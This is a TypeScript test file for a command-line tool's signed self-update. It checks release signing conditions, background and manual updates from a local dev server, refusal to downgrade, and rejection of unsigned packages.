test("G3: only a release is signed: publish's build (BOARD_CLI_RELEASE=1, BOARD_BUILD) from a clean checkout on GitHub's main, with a key the CLI trusts", async () => {
  const pack = await packScript();
  assert.match(pack.releaseKeyFile({}), /\/\.config\/appos\/keys\/board-cli-release\.pem$/);
  assert.equal(pack.releaseKeyFile({ BOARD_CLI_RELEASE_KEY: "/keys/release.pem" }), "/keys/release.pem");
  const keyFile = join(temp("key"), "release.pem");
  writeFileSync(keyFile, RELEASE.export({ type: "pkcs8", format: "pem" }), { mode: 0o600 });
  const cli: Cli = { version: "0.1.1", stamp: 3_000, contract: 3 };
  const tgz = cliTgz(cli);
  const release = { name: PACKAGE, version: "0.1.1", stamp: 3_000 };
  const { root, git, upstream } = repoOnMain();
  const env = { BOARD_CLI_RELEASE: "1", BOARD_BUILD: "77" };
  const sign = (options: Options = {}) => pack.releaseSignature(tgz, release, { env, keyFile, keys: KEYS, root, upstream, ...options });

  // Not a release (any other build, the key here or not): unsigned.
  assert.equal(sign({ env: {} }), undefined);
  assert.equal(sign({ env: { BOARD_BUILD: "77" } }), undefined);
  // A release: signed as its build, and what it signs is what the CLI installs.
  const made = sign();
  assert.equal(made?.build, 77);
  assert.equal(verifyRelease(tgz, { ...release, build: 77 }, made!.signature, KEYS), true);
  useConfig();
  const base = attach("A");
  const { dir } = npmInstall({ version: "0.1.1", stamp: 2_000, contract: 3 });
  const { npm } = fakeNpm(dir);
  assert.equal((await selfUpdate({ cliDir: dir, fetcher: boardsServing({ A: { cli, tgz, build: 77, signature: made!.signature } }, base).fetcher, npm, keys: KEYS })).done, "updated");

  // A release refuses: a changed or an untracked file, a HEAD that isn't on main, no build number, no key, a key the
  // CLI doesn't trust.
  writeFileSync(join(root, "a.txt"), "changed\n");
  assert.throws(() => sign(), /clean checkout; .+ has changes:\n M a\.txt/);
  git("checkout", "-q", "--", "a.txt");
  writeFileSync(join(root, "new.ts"), "export {};\n");
  assert.throws(() => sign(), /has changes:\n\?\? new\.ts/);
  rmSync(join(root, "new.ts"));
  git("commit", "-q", "--allow-empty", "-m", "b");
  assert.throws(() => sign(), /isn't on .+'s main/);
  git("reset", "-q", "--hard", "HEAD~1");
  assert.throws(() => sign({ env: { BOARD_CLI_RELEASE: "1" } }), /needs its build number: BOARD_BUILD is unset/);
  assert.throws(() => sign({ keyFile: join(temp("nokey"), "release.pem") }), /must be signed/);
  assert.throws(() => sign({ keys: RELEASE_KEYS }), /isn't one the board CLI trusts/);
});

test("a checkout's CLI doesn't update itself, and says so", async () => {
  useConfig();
  attach("A");
  const result = await selfUpdate({ cliDir: CLI_DIR, fetcher: async () => assert.fail("no request"), npm: async () => assert.fail("no npm") });
  assert.equal(result.done, "skipped");
  assert.match(result.done === "skipped" ? result.why : "", /runs from a checkout \(.+\), which doesn't update itself\. Update it: git -C .+ pull && .+install\.sh$/);
});

// ── For real: npm, a temporary prefix, board dev-server ──

const run = (file: string, args: string[], env: NodeJS.ProcessEnv) =>
  new Promise<{ code: number; out: string; err: string }>((done) => {
    execFile(file, args, { env, timeout: 120_000 }, (error, stdout, stderr) => done({ code: error ? Number((error as { code?: unknown }).code ?? 1) || 1 : 0, out: String(stdout), err: String(stderr) }));
  });

test("for real: an npm install of the CLI updates itself from board dev-server, in the background and with board update", { timeout: 180_000 }, async () => {
  const work = temp("real");
  const config = useConfig(join(work, "config"));
  mkdirSync(config, { recursive: true });
  // npm, kept to this test: its own cache and config, offline (the packages have no dependencies to fetch).
  const npmrc = join(work, "npmrc");
  writeFileSync(npmrc, "");
  const env: NodeJS.ProcessEnv = {
    PATH: `${dirname(process.execPath)}:${process.env.PATH ?? ""}`,
    HOME: work,
    BOARD_CONFIG_DIR: config,
    npm_config_cache: join(work, "npm-cache"),
    npm_config_userconfig: npmrc,
    npm_config_offline: "true",
    npm_config_update_notifier: "false",
  };
  // The CLI as npm installs it, from this build's dist, at a given stamp. Its one runtime dependency, aui-auth, is
  // linked into the prefix's node_modules (where the installed CLI finds it), so npm fetches nothing.
  const cliRoot = resolve(fileURLToPath(new URL("..", import.meta.url)));
  const packed = (stamp: number) => {
    const at = join(work, `pkg-${stamp}`);
    cpSync(join(cliRoot, "dist"), join(at, "dist"), { recursive: true, filter: (src) => !src.endsWith(".test.js") });
    for (const name of ["bin", "plugin", "channel-plugin"]) cpSync(join(cliRoot, name), join(at, name), { recursive: true });
    writeFileSync(join(at, "dist/stamp.json"), JSON.stringify({ stamp }));
    // It trusts the tests' release key, not the real ones: what the tests sign, it installs.
    const keys = join(at, "dist/release.js");
    const source = readFileSync(keys, "utf8");
    assert.ok(source.includes(RELEASE_KEYS[0]!));
    writeFileSync(keys, source.replace(RELEASE_KEYS[0]!, KEYS[0]!));
    const { name, version, type, bin, engines } = JSON.parse(readFileSync(join(cliRoot, "package.json"), "utf8"));
    writeFileSync(join(at, "package.json"), JSON.stringify({ name, version, type, bin, engines }));
    return at;
  };
  const tgz = async (stamp: number) => {
    const at = packed(stamp);
    const packedTo = join(work, `out-${stamp}`);
    mkdirSync(packedTo);
    const r = await new Promise<{ code: number; err: string }>((done) =>
      execFile("npm", ["pack", "--ignore-scripts", "--pack-destination", packedTo], { cwd: at, env }, (error, _o, stderr) => done({ code: error ? 1 : 0, err: String(stderr) })),
    );
    assert.equal(r.code, 0, r.err);
    return join(packedTo, readdirSync(packedTo)[0]!);
  };
  const prefix = join(work, "prefix");
  const installed = join(prefix, "lib/node_modules/@agentbase/board");
  const npmInstallFile = async (file: string) => {
    const r = await run("npm", ["install", "--global", "--prefix", prefix, "--ignore-scripts", "--no-audit", "--no-fund", "--loglevel=error", file], env);
    assert.equal(r.code, 0, r.err);
  };
  const base = Math.floor(Date.now() / 1000) - 86_400;
  const [older, newer_, newest, unsignedNewer] = await Promise.all([tgz(base), tgz(base + 3600), tgz(base + 7200), tgz(base + 10_800)]);
  const version = (JSON.parse(readFileSync(join(cliRoot, "package.json"), "utf8")) as { version: string }).version;
  await npmInstallFile(older);
  mkdirSync(join(prefix, "lib/node_modules"), { recursive: true });
  symlinkSync(resolve(cliRoot, "node_modules/aui-auth"), join(prefix, "lib/node_modules/aui-auth"));
  const board = (...args: string[]) => run(process.execPath, [join(installed, "bin/board.js"), ...args], env);
  const stampNow = () => onDisk(installed)?.stamp;
  assert.equal(stampNow(), base);

  // A board on this machine that serves the newer CLI, signed, as a Board build serves its own.
  const newerBytes = readFileSync(newer_);
  const server = await startDevServer({ cli: newerBytes, cliRelease: { build: 2, signature: signed({ version, stamp: base + 3600 }, newerBytes, 2) } });
  let unsignedServer: Awaited<ReturnType<typeof startDevServer>> | undefined;
  try {
    const attached = await board("attach", server.url, "--dev-user", "ada", "--name", "Team", "--prefix", "TEAM");
    assert.equal(attached.code, 0, attached.err);

    // board update: now, and it says so.
    const updated = await board("update");
    assert.equal(updated.code, 0, updated.err);
    assert.match(updated.out.trim(), /^board updated to \d+\.\d+\.\d+ \(.+\), from TEAM; it was \d+\.\d+\.\d+ \(.+\)\.$/);
    assert.equal(stampNow(), base + 3600);
    const current = await board("update");
    assert.match(current.out.trim(), /^board is up to date: .+\. No attached board serves a newer one\.$/);

    // In the background: a command an hour after the last check starts it and goes on; the next one says it, once.
    await npmInstallFile(older);
    assert.equal(stampNow(), base);
    rmSync(join(config, "update-check.json"), { force: true });
    const started = await board("boards");
    assert.equal(started.code, 0, started.err);
    assert.match(started.out, /TEAM {2}Team/);
    for (let waited = 0; stampNow() !== base + 3600; waited += 200) {
      assert.ok(waited < 60_000, "the background update installed the newer CLI within a minute");
      await new Promise((r) => setTimeout(r, 200));
    }
    for (let waited = 0; readdirSync(config).includes("update.lock") || !readdirSync(config).includes("update-news.json"); waited += 100) {
      assert.ok(waited < 10_000, "the background update finished");
      await new Promise((r) => setTimeout(r, 100));
    }
    const said = await board("boards");
    assert.equal(said.err.trim(), said.err.trim().split("\n")[0], "one line");
    assert.match(said.err.trim(), /^board updated to \d+\.\d+\.\d+ \(.+\)$/);
    assert.equal((await board("boards")).err, "", "said once; and within the hour no check starts");

    // Never down: a newer CLI installed by hand stays, though the board serves an older one.
    await npmInstallFile(newest);
    const stays = await board("update");
    assert.match(stays.out, /up to date/);
    assert.equal(stampNow(), base + 7200);

    // Never unsigned: another board serves a newer CLI with no release signature; it isn't installed, and says so.
    unsignedServer = await startDevServer({ cli: readFileSync(unsignedNewer) });
    const attachedLab = await board("attach", unsignedServer.url, "--dev-user", "ada", "--name", "Lab", "--prefix", "LAB");
    assert.equal(attachedLab.code, 0, attachedLab.err);
    const refused = await board("update");
    assert.equal(refused.code, 1);
    assert.match(refused.err.trim(), /^board: the update to .+ failed: LAB serves it with no release signature, so it isn't installed, and this CLI stays .+\.$/);
    assert.equal(stampNow(), base + 7200);
  } finally {
    await server.close();
    await unsignedServer?.close();
    rmSync(work, { recursive: true, force: true });
  }
});
